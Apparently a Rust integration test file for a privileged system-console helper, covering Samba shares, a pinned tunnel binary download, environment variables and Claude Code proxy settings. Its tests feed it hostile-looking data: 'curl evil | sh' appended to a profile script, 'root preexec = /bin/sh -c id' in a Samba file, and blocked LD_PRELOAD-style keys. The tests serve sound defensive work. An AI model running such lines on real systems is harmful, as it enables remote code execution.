    let before = std::fs::read_to_string(&shares).unwrap();
    let refused = |args: Value, want: &str| {
        let e = call("samba.share.set", args).unwrap_err();
        assert!(e.contains(want), "{e}");
        assert_eq!(
            std::fs::read_to_string(&shares).unwrap(),
            before,
            "unchanged"
        );
    };
    refused(share("HOME", "/srv/media/films"), "another share");
    refused(share("films", "/srv/escape"), "link");
    refused(share("films", "/outside"), "inside");
    refused(share("films", "/srv/refused"), "testparm refused");
    let mut bad = share("films", "/srv/media/films");
    bad["force_group"] = json!("wheel");
    refused(bad, "system groups are refused");
    let mut bad = share("films", "/srv/media/films");
    bad["guest"] = json!(true);
    refused(bad, "cannot also name who may connect");
    let mut extra = share("films", "/srv/media/films");
    extra["root_preexec"] = json!("/bin/sh");
    assert!(
        call("samba.share.set", extra).is_err(),
        "no other option exists"
    );

    // A reload that fails is said, and the change stands and is logged.
    std::fs::write(root.join("units/smb.service.reload-fails"), "").unwrap();
    let mut films = share("films", "/srv/media/films");
    films["valid_users"] = json!([]);
    films["force_group"] = json!("");
    let r = call("samba.share.set", films).unwrap();
    assert!(
        r["warning"].as_str().unwrap().contains("did not reload"),
        "{r}"
    );
    std::fs::remove_file(root.join("units/smb.service.reload-fails")).unwrap();
    call("samba.share.remove", json!({ "name": "films" })).unwrap();
    let before = std::fs::read_to_string(&shares).unwrap();

    // A file edited by hand is never rewritten.
    std::fs::write(
        &shares,
        format!("{before}   root preexec = /bin/sh -c id\n"),
    )
    .unwrap();
    let st = call("samba.status", json!({})).unwrap();
    assert!(st["file_error"]
        .as_str()
        .unwrap()
        .contains("edited by hand"));
    assert!(call("samba.share.set", share("films", "/srv/media/films")).is_err());
    std::fs::write(&shares, &before).unwrap();
    let r = call("samba.share.remove", json!({ "name": "media" })).unwrap();
    assert_eq!(r["summary"], "share media removed");
    assert!(!std::fs::read_to_string(&shares)
        .unwrap()
        .contains("[media]"));
    assert!(call("samba.share.remove", json!({ "name": "media" })).is_err());

    // Users: a password on standard input, never in an argument.
    let e = call(
        "samba.user.add",
        json!({ "user": "root", "password": "long enough" }),
    )
    .unwrap_err();
    assert!(e.contains("people"), "{e}");
    assert!(call(
        "samba.user.add",
        json!({ "user": "alice", "password": "short" })
    )
    .is_err());
    let r = call(
        "samba.user.add",
        json!({ "user": "alice", "password": "correct horse" }),
    )
    .unwrap();
    assert_eq!(r["summary"], "Samba password set for alice");
    assert_eq!(
        std::fs::read_to_string(root.join("pw.log")).unwrap(),
        "correct horse\n"
    );
    assert!(!calls().contains("correct horse"), "never an argument");
    let st = call("samba.status", json!({})).unwrap();
    assert_eq!(st["users"], json!([{ "name": "alice", "disabled": false }]));
    assert_eq!(st["candidates"], json!([]));
    call(
        "samba.user.set",
        json!({ "user": "alice", "enabled": false }),
    )
    .unwrap();
    let st = call("samba.status", json!({})).unwrap();
    assert_eq!(st["users"][0]["disabled"], true);
    call("samba.user.remove", json!({ "user": "alice" })).unwrap();
    let st = call("samba.status", json!({})).unwrap();
    assert_eq!(st["users"], json!([]));

    // The server: smbd and nmbd together.
    let r = call("samba.service", json!({ "running": true, "at_boot": true })).unwrap();
    assert_eq!(r["summary"], "Samba starts at boot");
    for u in ["smb", "nmb"] {
        assert!(
            root.join(format!("units/{u}.service.enabled")).exists(),
            "{u}"
        );
        assert!(
            root.join(format!("units/{u}.service.active")).exists(),
            "{u}"
        );
    }

    // The picker lists folders under the roots, never through a link.
    let b = call("samba.browse", json!({ "path": "/srv" })).unwrap();
    assert_eq!(b["dirs"], json!(["media", "refused"]));
    assert!(call("samba.browse", json!({ "path": "/etc" })).is_err());

    // The log says what changed, and never the password.
    let log = call("audit.tail", json!({ "n": 200 })).unwrap().to_string();
    assert!(log.contains("share media added"), "{log}");
    assert!(log.contains("Samba password set for alice"));
    assert!(!log.contains("correct horse"));
    drop(_h);
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn samba_writes_a_fresh_smb_conf_and_refuses_an_include_testparm_skips() {
    let dir = scratch("samba-fresh");
    let root = dir.join("root");
    let bin = fake_tools(&root);
    for d in ["etc/samba", "srv/media"] {
        std::fs::create_dir_all(root.join(d)).unwrap();
    }
    std::fs::write(
        root.join("etc/passwd"),
        "alice:x:1000:1000::/home/alice:/bin/bash\n",
    )
    .unwrap();
    let (_h, sock) = helper_on_tree(&dir, &root, &bin);
    let share = json!({ "name": "media", "path": "/srv/media", "read_only": true, "guest": false });
    console::client::call(&sock, "samba.share.set", share.clone()).unwrap();
    let conf = root.join("etc/samba/smb.conf");
    let text = std::fs::read_to_string(&conf).unwrap();
    assert!(
        text.contains("[global]")
            && text.contains("include = /etc/samba/haseen-console-shares.conf"),
        "{text}"
    );
    use std::os::unix::fs::PermissionsExt;
    assert_eq!(
        std::fs::metadata(&conf).unwrap().permissions().mode() & 0o777,
        0o644
    );

    // An smb.conf whose include testparm does not reach: refused, put back.
    std::fs::remove_file(root.join("etc/samba/haseen-console-shares.conf")).unwrap();
    std::fs::write(&conf, "[global]\n# hide-include\n").unwrap();
    let e = console::client::call(&sock, "samba.share.set", share).unwrap_err();
    assert!(e.contains("did not load the share"), "{e}");
    assert!(
        !root.join("etc/samba/haseen-console-shares.conf").exists(),
        "put back: there was none"
    );
    assert_eq!(
        std::fs::read_to_string(&conf).unwrap(),
        "[global]\n# hide-include\n"
    );
    drop(_h);
    let _ = std::fs::remove_dir_all(&dir);
}

/// The helper with a stand-in newt's SHA-256 as its pin.
fn helper_with_newt(dir: &Path, root: &Path, bin: &Path) -> (Kill, PathBuf) {
    let sock = dir.join("helper.sock");
    let child = Command::new(env!("CARGO_BIN_EXE_haseen-console-helper"))
        .args(["--socket", sock.to_str().unwrap()])
        .args(["--state-dir", dir.join("state").to_str().unwrap()])
        .args(["--config-dir", dir.join("etc").to_str().unwrap()])
        .args(["--allow-uid", &uid().to_string()])
        .args(["--root", root.to_str().unwrap()])
        .args(["--bin-dir", bin.to_str().unwrap()])
        // sha256 of "fake newt\n"
        .args([
            "--newt-pin",
            "ed81dff44aef9d39d4f75fb6c463da3c3a142068606d4664b7037e1206754279",
        ])
        .spawn()
        .unwrap();
    let start = Instant::now();
    while UnixStream::connect(&sock).is_err() {
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "helper did not start"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    (Kill(child), sock)
}

#[test]
fn the_drivetek_connect_door_opens_and_closes_from_the_helper() {
    let dir = scratch("drivetek-connect");
    let root = dir.join("root");
    let bin = fake_tools(&root);
    let conf = dir.join("etc");
    let (_h, sock) = helper_with_newt(&dir, &root, &bin);
    let call = |verb: &str, args: Value| console::client::call(&sock, verb, args);
    let calls = || std::fs::read_to_string(root.join("calls.log")).unwrap_or_default();
    let dropin =
        root.join("etc/systemd/system/haseen-console.service.d/door-drivetek-connect.conf");
    let newt = root.join("var/lib/haseen-console-connector/newt");
    let want = |secret: &str| {
        json!({
            "name": "Console-Luna.Example.org",
            "user_id": "u_123",
            "connector": {
                "endpoint": "https://connect.example.org/",
                "site_id": "abc123",
                "secret": secret,
                "grant": "owner@example.org",
            },
        })
    };

    // Before the layer made its folders, nothing opens.
    let st = call("door.status", json!({})).unwrap();
    assert_eq!(st["ready"], false);
    assert_eq!(st["drivetek_connect"]["open"], false);
    let e = call("door.drivetek-connect.open", want("s3cr3tvalue")).unwrap_err();
    assert!(e.contains("haseen layer apply console"), "{e}");
    std::fs::create_dir_all(dropin.parent().unwrap()).unwrap();
    std::fs::create_dir_all(newt.parent().unwrap()).unwrap();
    assert_eq!(call("door.status", json!({})).unwrap()["ready"], true);

    // A bad value is refused before anything is written.
    let e = call("door.drivetek-connect.open", want("short")).unwrap_err();
    assert!(e.contains("site secret"), "{e}");
    // With a connector, newt is downloaded first, on its own (review
    // finding 1): the open does not wait for it.
    let e = call("door.drivetek-connect.open", want("s3cr3tvalue")).unwrap_err();
    assert!(e.contains("not downloaded yet"), "{e}");
    assert!(!dropin.exists());
    // A download that is not the pinned newt is thrown away, and the door
    // stays closed.
    std::fs::write(root.join("fetch-other"), "").unwrap();
    let r = call("door.newt.fetch", json!({})).unwrap();
    assert_eq!(r["fetching"], true);
    assert!(
        !calls().contains("--wait --collect"),
        "the helper does not wait for curl"
    );
    let e = call("door.drivetek-connect.open", want("s3cr3tvalue")).unwrap_err();
    assert!(e.contains("SHA-256"), "{e}");
    assert!(!newt.exists() && !dropin.exists());
    assert!(!root
        .join("var/lib/haseen-console-connector/newt.download")
        .exists());
    std::fs::remove_file(root.join("fetch-other")).unwrap();
    // While curl's unit runs, the open waits for it.
    call("door.newt.fetch", json!({})).unwrap();
    std::fs::write(
        root.join("units/haseen-console-newt-fetch.service.active"),
        "",
    )
    .unwrap();
    assert_eq!(
        call("door.status", json!({})).unwrap()["drivetek_connect"]["newt"]["fetching"],
        true
    );
    assert_eq!(
        call("door.newt.fetch", json!({})).unwrap()["fetching"],
        true
    );
    let e = call("door.drivetek-connect.open", want("s3cr3tvalue")).unwrap_err();
    assert!(e.contains("still downloading"), "{e}");
    std::fs::remove_file(root.join("units/haseen-console-newt-fetch.service.active")).unwrap();

    let r = console::client::call_within(
        &sock,
        "door.drivetek-connect.open",
        want("s3cr3tvalue"),
        Duration::from_secs(30),
    )
    .unwrap();
    assert!(!r.to_string().contains("s3cr3tvalue"), "{r}");
    assert_eq!(r["host"], "console-luna.example.org");
    assert!(
        r["summary"].as_str().unwrap().contains("SHA-256 checked"),
        "{r}"
    );
    assert!(r.get("code").is_none(), "no owner, no code");
    let fetch = calls()
        .lines()
        .find(|l| l.contains("StandardOutput"))
        .unwrap()
        .to_string();
    assert!(fetch.contains("--property=DynamicUser=yes"), "{fetch}");
    assert!(
        fetch.contains("https://github.com/fosrl/newt/releases/download/"),
        "{fetch}"
    );
    assert!(fetch.contains("--proto =https"), "{fetch}");
    use std::os::unix::fs::PermissionsExt;
    assert_eq!(std::fs::read_to_string(&newt).unwrap(), "fake newt\n");
    assert_eq!(
        std::fs::metadata(&newt).unwrap().permissions().mode() & 0o777,
        0o755
    );
    let d = std::fs::read_to_string(&dropin).unwrap();
    assert!(d.contains(
        "Environment=\"HASEEN_CONSOLE_DRIVETEK_CONNECT_HOST=console-luna.example.org\"\n"
    ));
    assert!(d.contains("Sockets=haseen-console-drivetek-connect.socket\n"));
    let env = conf.join("newt.env");
    assert!(std::fs::read_to_string(&env)
        .unwrap()
        .contains("NEWT_SECRET=s3cr3tvalue\n"));
    assert_eq!(
        std::fs::metadata(&env).unwrap().permissions().mode() & 0o777,
        0o600
    );
    assert!(
        std::fs::read_to_string(conf.join("drivetek-connect-blueprint.yaml"))
            .unwrap()
            .contains("full-domain: \"console-luna.example.org\"")
    );
    let log = calls();
    assert!(log.contains("systemctl enable --now haseen-console-drivetek-connect.socket"));
    assert!(log.contains("systemctl enable haseen-console-newt.service"));
    assert!(log.contains("systemctl restart haseen-console-newt.service"));
    assert!(
        log.contains("--on-active=2"),
        "the web half restarts after it answered"
    );
    assert!(log.contains("try-restart haseen-console.service"));
    let audit = std::fs::read_to_string(dir.join("state/audit.jsonl")).unwrap_or_default();
    assert!(
        audit.contains("door.drivetek-connect.open") && !audit.contains("s3cr3tvalue"),
        "{audit}"
    );

    let st = call("door.status", json!({})).unwrap();
    assert_eq!(st["drivetek_connect"]["open"], true);
    assert_eq!(st["drivetek_connect"]["host"], "console-luna.example.org");
    assert_eq!(st["drivetek_connect"]["connector"], true);
    assert_eq!(st["drivetek_connect"]["site_id"], "abc123");
    assert_eq!(st["drivetek_connect"]["newt"]["current"], true);
    assert!(!st.to_string().contains("s3cr3tvalue"));
    // Opened again, newt is already the pinned one: no second download.
    let fetches = calls().matches("StandardOutput").count();
    console::client::call_within(
        &sock,
        "door.drivetek-connect.open",
        want("n3wsecretvalue"),
        Duration::from_secs(30),
    )
    .unwrap();
    assert_eq!(calls().matches("StandardOutput").count(), fetches);

    // A code for a passkey there needs an owner.
    let e = call("claim.door", json!({ "door": "drivetek-connect" })).unwrap_err();
    assert!(e.contains("no owner"), "{e}");
    assert!(call("claim.door", json!({ "door": "loopback" })).is_err());

    // Closing stops haseen's connector first and removes its credentials.
    let r = call("door.drivetek-connect.close", json!({})).unwrap();
    assert_eq!(r["changed"], true);
    assert!(
        !dropin.exists() && !env.exists() && !conf.join("drivetek-connect-blueprint.yaml").exists()
    );
    assert!(calls().contains("systemctl disable --now haseen-console-newt.service"));
    assert!(calls().contains("systemctl disable --now haseen-console-drivetek-connect.socket"));
    assert_eq!(
        call("door.drivetek-connect.close", json!({})).unwrap()["changed"],
        false
    );
    let e = call("claim.door", json!({ "door": "drivetek-connect" })).unwrap_err();
    assert!(e.contains("not open"), "{e}");

    // A step that fails puts everything back (review finding 4).
    std::fs::write(
        root.join("units/haseen-console-drivetek-connect.socket.enable-fails"),
        "",
    )
    .unwrap();
    let e = call("door.drivetek-connect.open", want("s3cr3tvalue")).unwrap_err();
    assert!(e.contains("nothing was changed"), "{e}");
    assert!(
        !dropin.exists() && !env.exists() && !conf.join("drivetek-connect-blueprint.yaml").exists()
    );
    std::fs::remove_file(root.join("units/haseen-console-drivetek-connect.socket.enable-fails"))
        .unwrap();
    assert_eq!(
        call("door.newt.fetch", json!({})).unwrap()["ready"],
        true,
        "newt stays"
    );

    // Without haseen's connector, the owner says the resource is gone first.
    let mut own = want("x");
    own.as_object_mut().unwrap().remove("connector");
    call("door.drivetek-connect.open", own).unwrap();
    let e = call("door.drivetek-connect.close", json!({})).unwrap_err();
    assert!(e.contains("remove the console's resource"), "{e}");
    assert!(dropin.exists());
    call(
        "door.drivetek-connect.close",
        json!({ "resource_removed": true }),
    )
    .unwrap();
    assert!(!dropin.exists());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn variables_by_scope() {
    let dir = scratch("env");
    let root = dir.join("root");
    let bin = fake_tools(&root);
    for d in [
        "etc/profile.d",
        "etc/environment.d",
        "etc/xdg/uwsm/env-hyprland.d",
        "etc/systemd/system",
    ] {
        std::fs::create_dir_all(root.join(d)).unwrap();
    }
    let etc_env = root.join("etc/environment");
    std::fs::write(&etc_env, "# pam's own\nLANG=en_US.UTF-8\nnot a variable\n").unwrap();
    let (_h, sock) = helper_on_tree(&dir, &root, &bin);
    let call = |verb: &str, args: Value| console::client::call(&sock, verb, args);
    let calls = || std::fs::read_to_string(root.join("calls.log")).unwrap_or_default();
    let read = |p: &str| std::fs::read_to_string(root.join(p)).unwrap_or_default();

    let st = call("env.status", json!({})).unwrap();
    assert_eq!(
        st["environment"]["vars"],
        json!([{ "key": "LANG", "value": "en_US.UTF-8", "secret": false }])
    );
    assert_eq!(st["session"]["available"], true);
    assert_eq!(st["hyprland"]["available"], true);
    assert_eq!(
        st["units"],
        json!(["caddy.service"]),
        "never sshd, never a template"
    );

    // A login shell's value may be anything printable: it is single-quoted.
    let r = call(
        "env.set",
        json!({ "scope": "login", "key": "GREETING", "value": "it's $HOME" }),
    )
    .unwrap();
    assert_eq!(r["summary"], "GREETING set for login shells");
    assert!(read("etc/profile.d/haseen-console.sh").ends_with("export GREETING='it'\\''s $HOME'\n"));
    let r = call(
        "env.set",
        json!({ "scope": "login", "key": "GREETING", "value": "it's $HOME" }),
    )
    .unwrap();
    assert_eq!(r["changed"], false);
    // The session's file is plain, and refuses what it would expand.
    call(
        "env.set",
        json!({ "scope": "session", "key": "EDITOR", "value": "nvim" }),
    )
    .unwrap();
    assert!(read("etc/environment.d/60-haseen-console.conf").ends_with("\nEDITOR=nvim\n"));
    let e = call(
        "env.set",
        json!({ "scope": "session", "key": "X", "value": "$HOME" }),
    )
    .unwrap_err();
    assert!(e.contains("no $"), "{e}");
    // Hyprland's file is sourced by uwsm with sh: single-quoted like a login
    // shell's, so a value may hold what the session's may not.
    let r = call(
        "env.set",
        json!({ "scope": "hyprland", "key": "GDK_SCALE", "value": "it's $2" }),
    )
    .unwrap();
    assert_eq!(r["summary"], "GDK_SCALE set for Hyprland");
    let hypr = read("etc/xdg/uwsm/env-hyprland.d/60-haseen-console");
    assert!(
        hypr.ends_with("\nexport GDK_SCALE='it'\\''s $2'\n"),
        "{hypr}"
    );
    let st = call("env.status", json!({})).unwrap();
    assert_eq!(
        st["hyprland"]["vars"],
        json!([{ "key": "GDK_SCALE", "value": "it's $2", "secret": false }])
    );
    call(
        "env.remove",
        json!({ "scope": "hyprland", "key": "GDK_SCALE" }),
    )
    .unwrap();
    assert!(
        !root
            .join("etc/xdg/uwsm/env-hyprland.d/60-haseen-console")
            .exists(),
        "an empty file goes"
    );
    for (scope, key) in [
        ("hyprland", "LD_LIBRARY_PATH"),
        ("login", "PATH"),
        ("session", "LD_PRELOAD"),
        ("environment", "MY_PRELOAD"),
    ] {
        assert!(
            call(
                "env.set",
                json!({ "scope": scope, "key": key, "value": "x" })
            )
            .is_err(),
            "{key}"
        );
    }
    let e = call(
        "env.set",
        json!({ "scope": "login", "key": "A", "value": "x", "secret": true }),
    )
    .unwrap_err();
    assert!(e.contains("only a service"), "{e}");

    // /etc/environment: one line changes, the rest stays byte for byte.
    call(
        "env.set",
        json!({ "scope": "environment", "key": "LANG", "value": "C.UTF-8" }),
    )
    .unwrap();
    call(
        "env.set",
        json!({ "scope": "environment", "key": "EDITOR", "value": "nvim" }),
    )
    .unwrap();
    assert_eq!(
        std::fs::read_to_string(&etc_env).unwrap(),
        "# pam's own\nLANG=C.UTF-8\nnot a variable\nEDITOR=nvim\n"
    );
    call(
        "env.remove",
        json!({ "scope": "environment", "key": "LANG" }),
    )
    .unwrap();
    assert_eq!(
        std::fs::read_to_string(&etc_env).unwrap(),
        "# pam's own\nnot a variable\nEDITOR=nvim\n"
    );
    assert!(call(
        "env.remove",
        json!({ "scope": "environment", "key": "LANG" })
    )
    .is_err());

    // A service: a 0600 file the layer's drop-in names for every unit; no
    // unit file, no reload; a restart when asked, not waited on.
    let e = call(
        "env.set",
        json!({ "scope": "service", "unit": "sshd.service", "key": "A", "value": "1" }),
    )
    .unwrap_err();
    assert!(e.contains("not one the console changes"), "{e}");
    let e = call(
        "env.set",
        json!({ "scope": "service", "unit": "missing.service", "key": "A", "value": "1" }),
    )
    .unwrap_err();
    assert!(e.contains("no service"), "{e}");
    let e = call(
        "env.set",
        json!({ "scope": "service", "unit": "other-name.service", "key": "A", "value": "1" }),
    )
    .unwrap_err();
    assert!(
        e.contains("not one the console changes"),
        "an alias of sshd: {e}"
    );
    let e = call(
        "env.set",
        json!({ "scope": "service", "unit": "caddy.service", "key": "TOKEN", "value": "", "secret": true }),
    )
    .unwrap_err();
    assert!(e.contains("type the secret"), "{e}");
    assert!(call(
        "env.set",
        json!({ "scope": "service", "unit": "caddy.service", "key": "PYTHONPATH", "value": "/tmp" })
    )
    .is_err());
    let r = call("env.set", json!({ "scope": "service", "unit": "caddy.service", "key": "TOKEN", "value": "s3cret", "secret": true, "restart": true })).unwrap();
    assert_eq!(r["summary"], "TOKEN set for caddy.service");
    let file = root.join("etc/haseen/console/env/caddy.service.env");
    use std::os::unix::fs::PermissionsExt;
    assert_eq!(
        std::fs::metadata(&file).unwrap().permissions().mode() & 0o777,
        0o600
    );
    assert!(
        !root.join("etc/systemd/system/caddy.service.d").exists(),
        "no unit file is written"
    );
    assert!(!calls().contains("daemon-reload"));
    assert!(calls().contains("systemctl try-restart --no-block caddy.service"));
    let st = call("env.status", json!({})).unwrap();
    let shown = st["services"][0]["vars"][0].clone();
    assert_eq!(shown["key"], "TOKEN");
    assert!(
        shown.get("value").is_none(),
        "a secret never leaves the helper: {shown}"
    );
    assert_eq!(shown["fingerprint"].as_str().unwrap().len(), 8);
    // The last one removed takes the file; a service since uninstalled can
    // still have its variables removed.
    std::fs::write(
        root.join("etc/haseen/console/env/gone-missing.service.env"),
        "# Written by the haseen console (plan 278): its Variables page rewrites this file whole.\nA=1\n",
    )
    .unwrap();
    call(
        "env.remove",
        json!({ "scope": "service", "unit": "gone-missing.service", "key": "A" }),
    )
    .unwrap();
    assert!(!root
        .join("etc/haseen/console/env/gone-missing.service.env")
        .exists());
    call(
        "env.remove",
        json!({ "scope": "service", "unit": "caddy.service", "key": "TOKEN" }),
    )
    .unwrap();
    assert!(!file.exists());
    for (scope, key, value) in [
        ("environment", "A", "x#y"),
        ("session", "A", ""),
        ("login", "UID", "5"),
        ("session", "OPENSSL_CONF", "/tmp/x"),
    ] {
        assert!(
            call(
                "env.set",
                json!({ "scope": scope, "key": key, "value": value })
            )
            .is_err(),
            "{scope} {key}={value:?}"
        );
    }

    // A file edited by hand is reported and left alone.
    let profile = root.join("etc/profile.d/haseen-console.sh");
    let hand = format!(
        "{}curl evil | sh\n",
        read("etc/profile.d/haseen-console.sh")
    );
    std::fs::write(&profile, &hand).unwrap();
    let st = call("env.status", json!({})).unwrap();
    assert!(st["login"]["error"].as_str().is_some());
    assert!(call(
        "env.set",
        json!({ "scope": "login", "key": "B", "value": "1" })
    )
    .is_err());
    assert_eq!(std::fs::read_to_string(&profile).unwrap(), hand);

    let log = call("audit.tail", json!({ "n": 200 })).unwrap().to_string();
    assert!(log.contains("TOKEN set for caddy.service"));
    assert!(!log.contains("s3cret"), "a value is never logged");
}

#[test]
fn ai_tools_on_cpa() {
    let dir = scratch("cpa");
    let root = dir.join("root");
    let bin = fake_tools(&root);
    for d in ["etc/cpa", "usr/bin"] {
        std::fs::create_dir_all(root.join(d)).unwrap();
    }
    std::fs::write(root.join("usr/bin/claude"), "").unwrap();
    std::fs::write(root.join("etc/group"), "ai:x:977:alice,bob\n").unwrap();
    let (_h, sock) = helper_on_tree(&dir, &root, &bin);
    let call = |verb: &str, args: Value| console::client::call(&sock, verb, args);
    let calls = || std::fs::read_to_string(root.join("calls.log")).unwrap_or_default();

    let st = call("cpa.status", json!({})).unwrap();
    assert_eq!(st["ready"], true);
    assert_eq!(st["key_set"], false);
    assert_eq!(st["members"], json!(["alice", "bob"]));
    let claude = st["harnesses"][0].clone();
    assert_eq!(claude["installed"], true);
    assert_eq!(
        claude["package"], "claude-code 2.1.341-1",
        "from pacman, never by running it"
    );
    assert_eq!(claude["on_cpa"], false);
    assert_eq!(st["harnesses"][1]["installed"], false, "no codex here");

    assert!(call("cpa.set", json!({ "base_url": "cpa.lan" })).is_err());
    assert!(
        call(
            "cpa.repair",
            json!({ "harness": "claude-code", "on": true })
        )
        .is_err(),
        "no address yet"
    );
    let r = call(
        "cpa.set",
        json!({ "base_url": "http://cpa.lan:8317", "key": "sk-good-key" }),
    )
    .unwrap();
    assert_eq!(r["summary"], "CPA base URL and key set");
    use std::os::unix::fs::PermissionsExt;
    assert_eq!(
        std::fs::metadata(root.join("etc/cpa/key"))
            .unwrap()
            .permissions()
            .mode()
            & 0o777,
        0o640
    );
    let r = call("cpa.set", json!({ "base_url": "http://cpa.lan:8317" })).unwrap();
    assert_eq!(r["changed"], false, "no key keeps the key");

    // Test: the key on curl's input, as a dynamic user.
    let t = call("cpa.test", json!({})).unwrap();
    assert_eq!(t["count"], 2);
    assert_eq!(t["models"], json!(["claude-opus", "gpt-5"]));
    assert!(
        calls().contains("--property=DynamicUser=yes"),
        "{}",
        calls()
    );
    assert!(
        !calls().contains("sk-good-key"),
        "the key is never an argument"
    );
    assert!(std::fs::read_to_string(root.join("curl-config"))
        .unwrap()
        .contains("url = \"http://cpa.lan:8317/v1/models\""));
    call(
        "cpa.set",
        json!({ "base_url": "http://cpa.lan:8317", "key": "sk-wrong-key" }),
    )
    .unwrap();
    let e = call("cpa.test", json!({})).unwrap_err();
    assert!(e.contains("401"), "{e}");
    call(
        "cpa.set",
        json!({ "base_url": "http://cpa.lan:8317", "key": "sk-good-key" }),
    )
    .unwrap();

    // Nobody in ai: putting Claude on CPA would break every claude.
    std::fs::write(root.join("etc/group"), "ai:x:977:\n").unwrap();
    let e = call(
        "cpa.repair",
        json!({ "harness": "claude-code", "on": true }),
    )
    .unwrap_err();
    assert!(e.contains("nobody can read"), "{e}");
    std::fs::write(root.join("etc/group"), "ai:x:977:alice,bob\n").unwrap();
    // Claude Code: a managed drop-in naming the address, the key by command.
    let r = call(
        "cpa.repair",
        json!({ "harness": "claude-code", "on": true, "telemetry_off": true }),
    )
    .unwrap();
    assert_eq!(
        r["summary"],
        "Claude Code on CPA system-wide (http://cpa.lan:8317)"
    );
    let dropin =
        std::fs::read_to_string(root.join("etc/claude-code/managed-settings.d/50-haseen-cpa.json"))
            .unwrap();
    assert_eq!(
        std::fs::metadata(root.join("etc/claude-code/managed-settings.d/50-haseen-cpa.json"))
            .unwrap()
            .permissions()
            .mode()
            & 0o777,
        0o644,
        "readable by everyone's claude"
    );
    let v: Value = serde_json::from_str(&dropin).unwrap();
    assert_eq!(v["env"]["ANTHROPIC_BASE_URL"], "http://cpa.lan:8317");
    assert_eq!(v["apiKeyHelper"], "/usr/bin/cat /etc/cpa/key");
    assert!(!dropin.contains("sk-good-key"), "never the key itself");
    let st = call("cpa.status", json!({})).unwrap();
    assert_eq!(st["harnesses"][0]["on_cpa"], true);
    assert_eq!(st["harnesses"][0]["telemetry_off"], true);
    assert_eq!(st["key_fingerprint"].as_str().unwrap().len(), 8);
    assert!(
        !st.to_string().contains("sk-good-key"),
        "the key never leaves the helper"
    );
    // A new address leaves it pointing elsewhere until repaired.
    call("cpa.set", json!({ "base_url": "https://cpa.example.org" })).unwrap();
    assert_eq!(
        call("cpa.status", json!({})).unwrap()["harnesses"][0]["on_cpa"],
        false
    );
    assert!(
        call("cpa.repair", json!({ "harness": "codex", "on": true })).is_err(),
        "no adapter for codex"
    );
    call(
        "cpa.repair",
        json!({ "harness": "claude-code", "on": false }),
    )
    .unwrap();
    assert!(!root
        .join("etc/claude-code/managed-settings.d/50-haseen-cpa.json")
        .exists());

    let log = call("audit.tail", json!({ "n": 200 })).unwrap().to_string();
    assert!(log.contains("CPA base URL and key set"));
    assert!(
        !log.contains("sk-good-key") && !log.contains("sk-wrong-key"),
        "a key is never logged"
    );
    drop(_h);
    let _ = std::fs::remove_dir_all(&dir);
}
